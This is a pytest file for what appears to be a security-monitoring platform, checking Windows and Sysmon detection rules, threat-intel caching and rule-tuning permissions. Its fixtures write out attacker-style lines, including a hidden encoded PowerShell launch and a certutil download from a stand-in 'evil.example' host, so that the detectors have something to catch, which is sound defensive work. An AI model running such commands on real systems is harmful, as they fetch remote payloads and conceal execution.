"""Stage 3 tests: All 14 detection rules, Sysmon XML, Threat Intel cache & rate-limit, Rule RBAC."""

from __future__ import annotations

import datetime as dt
from pathlib import Path

import pytest
from fastapi.testclient import TestClient

from api.server import create_app
from soc import auth, database, detector, incidents, normalizer, threat_intel
from soc.config import settings


def _ev(ts: str, eid: int, **kwargs):
    raw = {"time": ts, "EventID": eid, "Host": kwargs.pop("Host", "WIN-SRV01"), **kwargs}
    n = normalizer.normalize_event(raw)
    assert n is not None
    return n


def test_all_14_detection_rules() -> None:
    base = dt.datetime(2026, 12, 12, 10, 0, 0)
    t = lambda s: (base + dt.timedelta(seconds=s)).isoformat()

    events = []
    # R01 Brute-force + R14 compromise
    for i in range(5):
        events.append(_ev(t(i * 10), 4625, Account="admin", SourceIP="185.220.101.45"))
    events.append(_ev(t(60), 4624, Account="admin", SourceIP="185.220.101.45", LogonType=10))

    # R02 Password spraying
    for idx, acct in enumerate(["u1", "u2", "u3", "u4"]):
        events.append(_ev(t(200 + idx * 10), 4625, Account=acct, SourceIP="45.155.205.233"))

    # R03 Distributed brute-force
    for idx, ip in enumerate(["91.1.1.1", "91.1.1.2", "91.1.1.3", "91.1.1.4"]):
        events.append(_ev(t(400 + idx * 10), 4625, Account="ceo", SourceIP=ip))

    # R04 Suspicious external RDP
    events.append(_ev(t(600), 4624, Account="ops", SourceIP="198.51.100.22", LogonType=10))

    # R05 Privilege escalation + R08 Persistence chain
    events.append(_ev(t(700), 4720, Account="backdoor", SourceIP="192.168.1.50"))
    events.append(_ev(t(720), 4732, TargetUserName="Administrators", TargetSid="S-1-5-32-544", MemberName="CN=backdoor,DC=corp,DC=local"))

    # R06 Suspicious PowerShell
    events.append(_ev(t(800), 1, Account="ops", ProcessName="C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe", CommandLine="powershell.exe -NoP -W Hidden -Enc SQBFAFgA"))

    # R07 Scheduled Task
    events.append(_ev(t(850), 4698, Account="ops", TaskName="\\Updater\\Sync", CommandLine="C:\\Users\\Public\\run.ps1"))

    # R09 Port scanning (Sysmon ID 3 across 10 ports)
    for p in range(20, 30):
        events.append(_ev(t(900 + p), 3, SourceIP="10.0.0.99", DestIP="10.0.0.10", DestPort=p))

    # R10 Suspicious Service
    events.append(_ev(t(1000), 7045, Account="SYSTEM", ServiceName="EvilSvc", CommandLine="C:\\Windows\\Temp\\svc.exe"))

    # R11 Audit log cleared
    events.append(_ev(t(1050), 1102, Account="attacker"))

    # R12 Lateral movement across 3 hosts
    for idx, h in enumerate(["SRV-A", "SRV-B", "SRV-C"]):
        events.append(_ev(t(1100 + idx * 15), 4624, Account=" lateral_user", SourceIP="10.0.0.55", LogonType=3, Host=h))

    # R13 Suspicious LOLBin / Parent-Child
    events.append(_ev(t(1200), 1, Account="bob", ParentProcess="C:\\Program Files\\Microsoft Office\\WINWORD.EXE", ProcessName="C:\\Windows\\System32\\cmd.exe", CommandLine="cmd.exe /c whoami"))

    # R14 Lockout + Off-hours interactive login
    events.append(_ev(t(1300), 4740, Account="alice"))
    events.append(_ev("2026-12-12T02:30:00", 4624, Account="alice", SourceIP="192.168.1.33", LogonType=2))

    alerts = detector.detect(events, write_outputs=False)
    triggered_ids = {a["rule_id"] for a in alerts}
    expected_ids = {f"R{i:02d}" for i in range(1, 15)}
    matched_prefixes = {rid.split("_", 1)[0] for rid in triggered_ids}
    assert expected_ids.issubset(matched_prefixes), f"Missing rules: {expected_ids - matched_prefixes}"


def test_sysmon_xml_parsing() -> None:
    sysmon_xml = """
    <Events>
      <Event xmlns="http://schemas.microsoft.com/win/2004/08/events/event">
        <System><EventID>1</EventID><TimeCreated SystemTime="2026-12-12T12:00:00.0000000Z"/><Computer>WS-09</Computer><Channel>Microsoft-Windows-Sysmon/Operational</Channel></System>
        <EventData><Data Name="User">CORP\\jane</Data><Data Name="Image">C:\\Windows\\System32\\certutil.exe</Data><Data Name="CommandLine">certutil -urlcache -split -f http://evil.example/a.exe</Data></EventData>
      </Event>
      <Event xmlns="http://schemas.microsoft.com/win/2004/08/events/event">
        <System><EventID>22</EventID><TimeCreated SystemTime="2026-12-12T12:00:05.0000000Z"/><Computer>WS-09</Computer><Channel>Microsoft-Windows-Sysmon/Operational</Channel></System>
        <EventData><Data Name="User">CORP\\jane</Data><Data Name="QueryName">c2.evil.example</Data></EventData>
      </Event>
    </Events>
    """
    evs = normalizer.parse_windows_xml(sysmon_xml)
    assert len(evs) == 2
    assert evs[0]["EventID"] == 1
    assert evs[1]["DnsQuery"] == "c2.evil.example"
    alerts = detector.detect(evs, write_outputs=False)
    assert any(a["rule_id"] == "R13_SUSPICIOUS_PROCESS" for a in alerts)


def test_threat_intel_private_and_mocked_vt_cache(tmp_path: Path, monkeypatch: pytest.MonkeyPatch) -> None:
    db_file = tmp_path / "ti.db"
    database.init_db(db_file)

    priv = threat_intel.lookup_ip("192.168.1.25", db_path=db_file)
    assert priv.get("is_private") is True
    assert priv["geolocation"]["country"] == "Internal / Local"

    monkeypatch.setattr(settings, "virustotal_api_key", "fake-vt-key")
    calls = {"vt": 0, "geo": 0}

    class FakeResp:
        def __init__(self, status_code, payload):
            self.status_code = status_code
            self._payload = payload

        def json(self):
            return self._payload

    def fake_get(url, headers=None, timeout=6):
        if "virustotal.com" in url:
            calls["vt"] += 1
            return FakeResp(
                200,
                {
                    "data": {
                        "attributes": {
                            "last_analysis_stats": {"malicious": 12, "suspicious": 2, "harmless": 55, "undetected": 10},
                            "reputation": -45,
                            "asn": 64512,
                            "as_owner": "Bad Hosting",
                            "country": "DE",
                            "network": "185.220.101.0/24",
                        }
                    }
                },
            )
        calls["geo"] += 1
        return FakeResp(
            200,
            {
                "status": "success",
                "country": "Germany",
                "regionName": "Hesse",
                "city": "Frankfurt",
                "isp": "Bad Hosting GmbH",
                "as": "AS64512 Bad Hosting",
                "query": "185.220.101.45",
            },
        )

    monkeypatch.setattr(threat_intel.requests, "get", fake_get)
    first = threat_intel.lookup_ip("185.220.101.45", db_path=db_file)
    second = threat_intel.lookup_ip("185.220.101.45", db_path=db_file)

    assert first["cached"] is False
    assert second["cached"] is True
    assert first["virustotal"]["malicious"] == 12
    assert first["geolocation"]["city"] == "Frankfurt"
    assert calls["vt"] == 1 and calls["geo"] == 1


def test_rule_tuning_rbac_and_threat_intel_api(tmp_path: Path, monkeypatch: pytest.MonkeyPatch) -> None:
    db_file = tmp_path / "stage3_api.db"
    monkeypatch.setattr(settings, "db_path", db_file)
    database.init_db(db_file)
    auth.ensure_default_users(db_file)
    incidents.sync_detection_rules(db_file)

    with TestClient(create_app()) as client:
        l1_tok = client.post("/api/auth/login", json={"username": settings.l1_username, "password": settings.l1_password}).json()["token"]
        l2_tok = client.post("/api/auth/login", json={"username": settings.l2_username, "password": settings.l2_password}).json()["token"]

        rules = client.get("/api/rules", headers={"Authorization": f"Bearer {l1_tok}"}).json()["items"]
        assert len(rules) == 14

        # L1 cannot tune rules
        assert (
            client.patch(
                "/api/rules/R01_BRUTE_FORCE",
                json={"threshold": 3},
                headers={"Authorization": f"Bearer {l1_tok}"},
            ).status_code
            == 403
        )
        # L2 can tune rules
        r2 = client.patch(
            "/api/rules/R01_BRUTE_FORCE",
            json={"threshold": 3},
            headers={"Authorization": f"Bearer {l2_tok}"},
        )
        assert r2.status_code == 200 and r2.json()["threshold"] == 3

        # Private IP TI lookup works offline
        ti = client.post(
            "/api/threat-intel/lookup",
            json={"ip_address": "10.0.0.5"},
            headers={"Authorization": f"Bearer {l1_tok}"},
        )
        assert ti.status_code == 200 and ti.json()["is_private"] is True
